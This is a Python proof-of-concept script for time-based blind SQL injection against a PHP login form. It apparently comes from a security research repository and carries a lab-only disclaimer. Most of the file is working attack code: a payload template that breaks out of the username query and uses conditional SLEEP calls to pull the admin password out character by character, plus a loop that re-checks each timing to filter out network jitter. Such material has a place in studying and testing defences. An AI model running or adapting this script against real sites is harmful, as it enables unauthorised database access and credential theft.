#!/usr/bin/env python3
"""
================================================================================
  Time-Based Blind SQL Injection - Proof of Concept
  Repository  : sqli-research
  Author      : [Your Name]
  Target      : http://target-lab.local/login.php  (Isolated Lab Only)
  Python      : 3.8+

  DISCLAIMER  : This script is strictly for educational purposes and authorized
                security research on isolated localhost environments. Unauthorized
                use against any system you do not own or have explicit written
                permission to test is illegal and unethical.
================================================================================

  RESEARCH FOCUS — Anti-Latency "Double Verification" Logic
  ----------------------------------------------------------
  Time-Based Blind SQLi relies on measuring server response delay (e.g., SLEEP(3))
  to infer boolean truths one character at a time. The fundamental challenge in
  real-world testing is that network jitter, server load spikes, or TCP retransmits
  can cause an innocent request to exceed the threshold — producing a FALSE POSITIVE.

  A naive script would silently accept these false positives, corrupting the entire
  extracted string. This PoC solves that with a "Double Verification" strategy:

    1. PRIMARY REQUEST   — If response time >= THRESHOLD, do NOT immediately confirm.
    2. VERIFICATION REQUEST — Fire a second, identical payload immediately.
       - If BOTH requests sleep → genuine SLEEP(3) trigger → character CONFIRMED.
       - If only the first was slow → network anomaly → character REJECTED.

  This dramatically reduces false positives and mirrors the kind of defensive
  engineering thinking expected in professional security tooling (e.g., sqlmap's
  --time-sec with adaptive calibration).
================================================================================
"""

import requests
import string
import time
import sys

# ──────────────────────────────────────────────────────────────────────────────
#  CONFIGURATION
# ──────────────────────────────────────────────────────────────────────────────

# Sanitized target — points to an isolated lab VM/container only.
URL_TARGET = "http://target-lab.local/login.php"

# The backend query (reconstructed via white-box analysis) wraps the username
# in parentheses: ... WHERE username=('$username') ...
# Our payload closes that parenthesis, injects conditional SLEEP, then comments
# out the remainder of the original query with '#'.
#
# Payload anatomy:
#   admin')          → closes the original ('$username'  context
#   AND IF(...)      → conditional: TRUE  → SLEEP(3), FALSE → 0 (instant)
#   SELECT SUBSTRING(password, {pos}, 1) → extract one character at position {pos}
#   FROM users WHERE username='admin'    → scope to the target row
#   #                                    → MySQL line comment — neutralizes the
#                                          rest of the original query safely
PAYLOAD_TEMPLATE = (
    "admin') AND IF("
    "(SELECT SUBSTRING(password,{pos},1) FROM users WHERE username='admin')"
    "='{char}', SLEEP(3), 0) #"
)

# POST parameter names observed in the login form
POST_FIELD_USERNAME = "username"
POST_FIELD_PASSWORD = "password"

# ──────────────────────────────────────────────────────────────────────────────
#  TIMING PARAMETERS
# ──────────────────────────────────────────────────────────────────────────────

SLEEP_DURATION   = 3.0   # seconds injected via SLEEP(3)
THRESHOLD        = 3.0   # seconds — response times >= this trigger verification
REQUEST_TIMEOUT  = 10    # seconds — hard cap per HTTP request
MAX_PASSWORD_LEN = 40    # maximum characters to attempt extracting

# Character search space — common password charset, ordered by frequency to
# reduce average requests per character in practice.
CHARSET = string.ascii_lowercase + string.digits + string.ascii_uppercase + "!@#$%^&*-_"


# ──────────────────────────────────────────────────────────────────────────────
#  CORE FUNCTIONS
# ──────────────────────────────────────────────────────────────────────────────

def send_payload(session: requests.Session, payload: str) -> float:
    """
    Sends a single POST request with the given payload as the username field.

    Returns:
        elapsed (float): Response time in seconds.
                         Returns -1.0 on connection error to allow graceful handling.
    """
    data = {
        POST_FIELD_USERNAME: payload,
        POST_FIELD_PASSWORD: "irrelevant",  # password value is never evaluated
    }
    try:
        start = time.perf_counter()
        session.post(URL_TARGET, data=data, timeout=REQUEST_TIMEOUT)
        elapsed = time.perf_counter() - start
        return elapsed
    except requests.exceptions.Timeout:
        # Request exceeded REQUEST_TIMEOUT entirely — treat as inconclusive.
        print("\n  [!] Request timed out — skipping this candidate.")
        return -1.0
    except requests.exceptions.ConnectionError as exc:
        print(f"\n  [!] Connection error: {exc}")
        return -1.0


def verify_character(session: requests.Session, pos: int, char: str) -> bool:
    """
    ─────────────────────────────────────────────────────────────────────────
    DOUBLE VERIFICATION LOGIC  (core anti-false-positive mechanism)
    ─────────────────────────────────────────────────────────────────────────

    Step 1 — PRIMARY:
        Send the payload for (pos, char). Measure elapsed time.
        If elapsed < THRESHOLD  → character is WRONG. Return False immediately.
        If elapsed >= THRESHOLD → POSSIBLE match. Do NOT confirm yet.

    Step 2 — VERIFICATION (only reached when Step 1 is slow):
        Re-send the IDENTICAL payload immediately.
        If this second request is ALSO slow (>= THRESHOLD):
            → The server genuinely executed SLEEP(3) twice.
            → Character CONFIRMED. Return True.
        If the second request is FAST:
            → The first delay was environmental noise (network jitter, GC pause,
              CPU spike on the server, TCP retransmit, etc.).
            → Character REJECTED as a false positive. Return False.

    This two-stage gating is the key engineering decision that separates
    reliable automated extraction from a naive polling loop.
    ─────────────────────────────────────────────────────────────────────────

    Args:
        session: Persistent requests.Session (keeps TCP connection alive).
        pos    : 1-based character position within the target field.
        char   : Candidate character being tested.

    Returns:
        True  if character at `pos` is confirmed to be `char`.
        False otherwise.
    """
    payload = PAYLOAD_TEMPLATE.format(pos=pos, char=char)

    # ── Step 1: Primary request ──────────────────────────────────────────────
    elapsed_primary = send_payload(session, payload)

    if elapsed_primary < 0:
        # Connection-level error — skip candidate
        return False

    if elapsed_primary < THRESHOLD:
        # Fast response → IF condition was FALSE → wrong character
        return False

    # ── Slow primary response: enter verification stage ──────────────────────
    print(f"\n  [~] Slow response ({elapsed_primary:.2f}s) detected for '{char}' "
          f"at pos {pos}. Running verification...", end="", flush=True)

    # ── Step 2: Verification request ─────────────────────────────────────────
    elapsed_verify = send_payload(session, payload)

    if elapsed_verify < 0:
        print(" ✗ (connection error during verification)")
        return False

    if elapsed_verify >= THRESHOLD:
        # Both requests were slow → genuine SLEEP trigger
        print(f" ✓ CONFIRMED (verify: {elapsed_verify:.2f}s)")
        return True
    else:
        # Only the first was slow → false positive discarded
        print(f" ✗ FALSE POSITIVE discarded (verify: {elapsed_verify:.2f}s)")
        return False


def extract_password(session: requests.Session) -> str:
    """
    Iterates over each character position and tests each candidate in CHARSET.
    Stops early when no character matches a position (end of string reached).

    Returns:
        The extracted password string (may be partial if MAX_PASSWORD_LEN hit).
    """
    extracted = ""

    print("\n[*] Starting password extraction via Time-Based Blind SQLi")
    print(f"    Target  : {URL_TARGET}")
    print(f"    Charset : {len(CHARSET)} characters")
    print(f"    Sleep   : {SLEEP_DURATION}s  |  Threshold : {THRESHOLD}s")
    print(f"    Max len : {MAX_PASSWORD_LEN} characters\n")
    print("─" * 60)

    for pos in range(1, MAX_PASSWORD_LEN + 1):
        char_found = False

        print(f"[*] Probing position {pos:02d}...", end="", flush=True)

        for char in CHARSET:
            if verify_character(session, pos, char):
                extracted += char
                char_found = True
                print(f"\n[+] Position {pos:02d} → '{char}'  |  Extracted so far: '{extracted}'")
                break  # Move to next position
            else:
                # Print progress dots without newline for compact output
                print(".", end="", flush=True)

        if not char_found:
            # No character in CHARSET matched → end of string reached
            print(f"\n[*] No match at position {pos} — end of field reached.")
            break

    return extracted


# ──────────────────────────────────────────────────────────────────────────────
#  ENTRY POINT
# ──────────────────────────────────────────────────────────────────────────────

def main():
    print("=" * 60)
    print("  Time-Based Blind SQLi PoC — sqli-research")
    print("  [EDUCATIONAL USE / AUTHORIZED LAB ONLY]")
    print("=" * 60)

    # Use a Session to reuse the underlying TCP connection across requests,
    # which reduces per-request overhead and makes timing baselines more stable.
    with requests.Session() as session:
        password = extract_password(session)

    print("\n" + "─" * 60)
    if password:
        print(f"[✓] Extraction complete. Password: '{password}'")
    else:
        print("[!] Extraction yielded no results. Check connectivity and payload.")
    print("─" * 60)
    print("\n[*] Done.\n")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[!] Interrupted by user. Exiting.")
        sys.exit(0)